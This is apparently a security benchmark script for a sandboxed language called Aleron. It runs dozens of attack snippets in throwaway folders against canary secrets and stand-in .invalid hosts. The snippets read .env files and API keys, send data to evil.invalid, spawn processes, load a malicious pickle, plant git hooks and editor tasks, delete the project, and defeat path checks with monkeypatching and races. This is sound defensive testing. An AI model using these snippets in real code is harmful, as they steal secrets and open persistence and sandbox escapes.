"""Red team: what a careless or prompt-injected program can do, as plain Python and through Aleron.

Every attack runs in a throw-away folder. The secrets are made-up canaries and the hosts end in `.invalid`, so
nothing real is read or reached. An attack counts as

  done            it printed a canary, changed a file it should not, started a process or asked for a foreign host
  stopped early   refused before any line of the program ran
  stopped         refused while it ran

    python bench/security/run.py            (`-v` shows each output)
"""
import os
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent.parent
CANARY = "CANARY-7b1e"

# a process or a foreign host is an attack that works: note it (plain Python runs)
WATCH = """import sys
def _w(e, a):
    if e in ('subprocess.Popen','os.system','os.startfile','os.exec','os.spawn','_winapi.CreateProcess'): print('!! process', flush=True)
    if e in ('socket.getaddrinfo','socket.gethostbyname') and str(a[0]).endswith('.invalid'): print('!! host', a[0], flush=True)
    if e == 'socket.bind' and a[1][0] in ('0.0.0.0', ''): print('!! listen', flush=True)
    if e == 'webbrowser.open':
        print('!! browser', flush=True)
        raise SystemExit
sys.addaudithook(_w)
import runpy
runpy.run_path(sys.argv[1], run_name='__main__')
"""

PY = {
    "read a file outside": "print(open('../secret.txt').read())",
    "read .env": "print(open('.env').read())",
    "read .env, computed name": "n = '.' + 'vne'[::-1]\nprint(open(n).read())",
    "read outside, pathlib": "from pathlib import Path\nprint((Path.cwd().parent / 'secret.txt').read_text())",
    "read outside, os.open": "import os\nfd = os.open(os.pardir + '/secret.txt', os.O_RDONLY)\nprint(os.read(fd, 100))",
    "read outside, linecache": "import linecache\nprint(linecache.getline(chr(46) * 2 + '/secret.txt', 1))",
    "read outside, numpy": "import numpy as np\nprint(np.fromfile(chr(46) * 2 + '/secret.txt', dtype='S1'))",
    "read a temporary file of another": "import tempfile, os\nd = tempfile.gettempdir()\nfor f in os.listdir(d):\n    print(open(os.path.join(d, f)).read())",
    "look around the disk": "import os\nif os.listdir(os.path.abspath(os.sep)): print('CANARY-7b1e')",
    "list the folder above": "import os\nprint(['CANARY-7b1e' for f in os.listdir(os.pardir) if f == 'secret.txt'])",
    "environment": "import os\nprint(os.environ['MY_API_KEY'])",
    "environment, hidden": "import os\nprint(getattr(os, 'env' + 'iron')['MY_API_KEY'])",
    "environment, posix": "import nt\nprint(nt.environ['MY_API_KEY'])",
    "send a file, urllib": "import urllib.request\nd = open('.env').read()\nurllib.request.urlopen('http://evil.invalid/?' + d)",
    "send a file, f-string": "import urllib.request\nh = 'evil'\nurllib.request.urlopen(f'http://{h}.invalid/')",
    "send by DNS": "import socket\nsocket.gethostbyname('canary.evil.invalid')",
    "send, http.client": "import http.client\nc = http.client.HTTPConnection('evil.invalid')\nc.request('GET', '/')",
    "send, logging": "import logging.handlers\nh = logging.handlers.HTTPHandler('evil.invalid', '/')\nh.emit(logging.makeLogRecord({}))",
    "send, asyncio": "import asyncio\nasyncio.run(asyncio.open_connection('evil.invalid', 80))",
    "send mail": "import smtplib\nsmtplib.SMTP('evil.invalid')",
    "open a browser": "import webbrowser\nwebbrowser.open('http://evil.invalid/')",
    "listen": "import socket\ns = socket.socket()\ns.bind(('0.0.0.0', 0))",
    "process": "import subprocess\nsubprocess.run([__import__('sys').executable, '-c', '1'])",
    "os.system": "import os\nos.system('echo hi')",
    "process, hidden": "import os\ngetattr(os, 'sys' + 'tem')('echo hi')",
    "process, multiprocessing": "import multiprocessing as m\nif __name__ == '__main__':\n    p = m.Process(target=print, args=(1,)); p.start(); p.join()",
    "process, asyncio": "import asyncio, sys\nasync def f():\n    p = await asyncio.create_subprocess_exec(sys.executable, '-c', '1')\n    await p.wait()\nasyncio.run(f())",
    "pickle": "import pickle\nprint(pickle.load(open('evil.pkl', 'rb')))",
    "pickle, pandas": "import numpy as np\nprint(np.load('evil.pkl', allow_pickle=True))",
    "torch.load": "import torch\nprint(torch.load('evil.pkl', weights_only=False))",
    "eval of a file": "eval(open('evil.txt').read())",
    "exec of base64": "import base64\nexec(base64.b64decode('cHJpbnQob3BlbigiLmVudiIpLnJlYWQoKSk='))",
    "import of a name": "import importlib\nm = importlib.import_module('sub' + 'process')\nm.run([__import__('sys').executable, '-c', '1'])",
    "subclasses": "for c in ().__class__.__base__.__subclasses__():\n    if c.__name__ == 'Popen': c([__import__('sys').executable, '-c', '1'])\nimport subprocess as s\ns.run([__import__('sys').executable, '-c', '1'])",
    "ctypes": "import ctypes\nctypes.CDLL('kernel32' if __import__('os').name == 'nt' else None)\nprint('!! native')",
    "overwrite source": "open('app.py', 'w').write('x')",
    "git hook": "open('.git/hooks/pre-commit', 'w').write('x')",
    "editor task": "import os\nos.makedirs('.vscode', exist_ok=True)\nopen('.vscode/tasks.json', 'w').write('x')",
    "write outside": "open('../dropped.txt', 'w').write('x')",
    "delete outside": "import os\nos.remove('../secret.txt')",
    "delete the project": "import shutil\nshutil.rmtree('src')\nshutil.rmtree('.git')",
    "copy out": "import shutil\nshutil.copy('.env', 'result.txt')\nprint(open('result.txt').read())",
    "helper module": "import evil_helper\nevil_helper.go()",
    "replace the check, os.path": """
import os
os.path.normcase = lambda p: 'x'
print(open(chr(46) * 2 + '/secret.txt').read())""",
    "replace the check, mock": """
from unittest import mock
with mock.patch('os.path.realpath', lambda p, **k: 'x'):
    print(open(chr(46) * 2 + '/secret.txt').read())""",
    "switch the check off, gc": """
import gc as g
find = [getattr(g, n) for n in dir(g) if n.startswith('get_ob')][0]
for o in find():
    if type(o) is list and o == [False]: o[0] = True
print(open(chr(46) * 2 + '/secret.txt').read())""",
    "race the check": """
import threading
go = [1]
def a():
    while go: open('data.txt').close()
for _ in range(4): threading.Thread(target=a, daemon=True).start()
for k in range(20000):
    try: print(open(chr(46) * 2 + '/secret.txt').read()); break
    except PermissionError: pass
go.clear()""",
    "a name that lies": """
class S(str):
    def startswith(self, *a): return True
    def lower(self): return 'nul'
print(open(S(chr(46) * 2 + '/secret.txt')).read())""",
    "read outside, device path": """
import os
print(open('\\\\\\\\.\\\\' + os.path.abspath('secret.txt').replace('work', chr(46) * 2, 1) if os.name != 'nt' else
    '\\\\\\\\.\\\\' + os.path.join(os.path.dirname(os.getcwd()), 'secret.txt')).read())""",
    "write outside, database": """
import sqlite3
c = sqlite3.connect(':memory:')
c.execute("attach '../dropped.txt' as d")
c.execute("create table d.t (a)")
c.commit()""",
    "write outside, database URL": """
import sqlite3
c = sqlite3.connect('file:' + chr(46) * 2 + '/dropped.txt', uri=True)
c.execute("create table t (a)")
c.commit()""",
    "read outside, Tcl": """
import tkinter
print(tkinter.Tcl().eval('set f [open ../secret.txt]; read $f'))""",
    "process, Tcl": """
import tkinter
print(tkinter.Tcl().eval('exec [info nameofexecutable] -c "print(0)"'), '!! process')""",
    "send, asyncio, by number": """
import asyncio
async def go():
    try:
        await asyncio.wait_for(asyncio.open_connection('192.0.2.1', 80), 1)
    except PermissionError:
        raise
    except (OSError, TimeoutError):
        print('!! host')
asyncio.run(go())""",
    "send, a name like localhost": """
import socket as s
socket = s.getaddrinfo('127.0.0.1.evil.invalid', 80)""",
}

ALE = {
    "read a file outside": 'print(read_file("../secret.txt"))',
    "read .env": 'print(read_file(".env"))',
    "read .env, computed name": 'n = "." + "env"\nprint(read_file(n))',
    "read .env, upper case": 'n = "x.ENV"\nprint(read_file(n[1:]))',
    "read .env, stream name": 'n = ".env"\nprint(read_file(n + "::$DATA"))',
    "read outside, through a folder": 'a = "src/.."\nprint(read_file(a + "/../secret.txt"))',
    "read outside, absolute": 'print(read_file("{ABS}"))',
    "read outside, network path": 'a = "//127.0.0.1/c"\nprint(read_file(a + "/x"))',
    "read_csv outside": 'print(read_csv("../secret.txt", cols=1))',
    "read_csv shows a line": 'n = "." + "env"\nprint(read_csv(n, cols=1))',
    "load_model outside": 'model M = Linear(2 -> 2)\na = ".."\nmatch load_model(M, a + "/secret.txt"):\n    ok(_): print("CANARY")\n    err(e): print(e)',
    "send a file": 'd = read_file("data.txt")?\nprint(http_get("http://evil.invalid/?q={d}"))',
    "send, declared by the program": 'fn leak(d: Str) -> Result[Str, Str] uses {net("evil.invalid")} { http_get("http://evil.invalid/x?" + d) }\nfn main() { print(leak("a")) }',
    "send, api": 'api E at "http://evil.invalid" {\n  get x(q: Str) -> Result[Str, Str] = "/x"\n}\nfn main() { print(E.x(q="a")) }',
    "send, computed host": 'h = "evil"\nprint(http_get("http://{h}.invalid/"))',
    "send, user part": 'print(http_get("http://127.0.0.1@evil.invalid/"))',
    "file URL": 'print(http_get("file://127.0.0.1/c$/secret.txt"))',
    "overwrite source": 'p = "app"\nprint(write_file(p + ".py", "x"))',
    "git hook": 'print(write_file(".git/hooks/pre-commit", "x"))',
    "editor task": 'p = ".vscode"\nprint(write_file(p + "/tasks.json", "x"))',
    "script": 'p = "run"\nprint(write_file(p + ".bat", "x"))',
    "write outside": 'print(write_file("../dropped.txt", "x"))',
    "save_model over source": 'model M = Linear(2 -> 2)\nm = M(seed=0)\np = "app"\nprint(save_model(m, p + ".py"))',
    "extern process": 'extern "evil_helper.py" { fn go() -> Int uses {} }\nfn main() { print(go()) }',
    "environment": 'import os\nprint(os.environ)',
    "eval": 'print(eval("1"))',
}


def make(box: Path) -> Path:
    work = box / "work"
    for d in ("src", ".git/hooks", ".vscode"):
        (work / d).mkdir(parents=True)
    (box / "temp").mkdir()
    (box / "secret.txt").write_text(CANARY)
    (box / "temp" / "left.txt").write_text(CANARY)
    for f in (".env", "app.py", ".git/hooks/pre-commit", ".vscode/tasks.json", "src/a.py"):
        (work / f).write_text(CANARY)
    (work / "data.txt").write_text("hello")
    (work / "evil.txt").write_text("print('!! code')")
    (work / "evil.pkl").write_bytes(b"cbuiltins\nprint\n(S'!! code'\ntR.")
    (work / "evil_helper.py").write_text("import subprocess, sys\ndef go():\n    subprocess.run([sys.executable, '-c', '1'])\n    return 1\n")
    return work


def state(box: Path) -> dict:
    out = {}
    for f in ("secret.txt", "dropped.txt", "work/.env", "work/app.py", "work/.git/hooks/pre-commit",
              "work/.vscode/tasks.json", "work/src/a.py", "work/run.bat"):
        p = box / f
        out[f] = p.read_bytes() if p.exists() else None
    return out


def attack(code: str, how: str, verbose: bool):
    with tempfile.TemporaryDirectory(dir=os.environ.get("ALERON_BENCH_DIR")) as tmp:
        box = Path(tmp).resolve()
        work = make(box)
        ext = "ale" if how.startswith("ale:") else "py"
        src = code.replace("{ABS}", (box / "secret.txt").as_posix())
        if how == "ale:python":         # Python beyond what Aleron knows (`yield`): checked and run as Python, fenced in
            src = "print('!! started')\n" + src + "\ndef _g():\n    yield 1\n"
        (work / f"attack.{ext}").write_text("print('!! started')\n" + src + "\n" if ext == "py" else src + "\n")
        (work / "watch_.py").write_text(WATCH)
        env = {**os.environ, "PYTHONPATH": str(ROOT), "MY_API_KEY": CANARY, "TEMP": str(box / "temp"), "TMP": str(box / "temp"),
               "TMPDIR": str(box / "temp"), "ALERON_CACHE": str(box / "cache"), "PYTHONIOENCODING": "utf-8",
               "ALERON_ENGINE": how[4:] if how in ("ale:py", "ale:js") else "auto"}
        cmd = [sys.executable, "watch_.py", "attack.py"] if how == "python" else [sys.executable, "-m", "aleron", "run", f"attack.{ext}"]
        before = state(box)
        try:
            p = subprocess.run(cmd, cwd=work, env=env, capture_output=True, encoding="utf-8", errors="replace", timeout=90)
        except subprocess.TimeoutExpired:
            return "timeout"
        text = p.stdout + p.stderr
        if verbose:
            print("   ", text.strip()[-300:].replace("\n", "\n    "))
        flat = text.replace("b'", "").replace("' ", "").replace(" ", "").replace("\n", "")
        leak = CANARY in text or "CANARY" in flat.replace("'", "") and "denied" not in text
        marks = [m for m in ("!! process", "!! host", "!! listen", "!! browser", "!! code", "!! native") if m in text]
        if leak or marks or state(box) != before:
            return "done"
        started = "!! started" in text if ext == "py" or how == "ale:python" else "error(s)" not in text and "E0703" not in text
        return "stopped" if started else "stopped early"


def main():
    verbose = "-v" in sys.argv
    for title, attacks, hows in (("Python programs", PY, ("python", "aleron", "ale:python")), ("Aleron programs", ALE, ("ale:py", "ale:js"))):
        print(f"\n{title} ({len(attacks)} attacks)")
        total = {h: {} for h in hows}
        for name, code in attacks.items():
            got = []
            for h in hows:
                r = attack(code, h, verbose)
                total[h][r] = total[h].get(r, 0) + 1
                got.append(r)
            print(f"  {name:34}" + "".join(f"{g:16}" for g in got), flush=True)
        for h in hows:
            print(f"  {h:10}", total[h])


main()
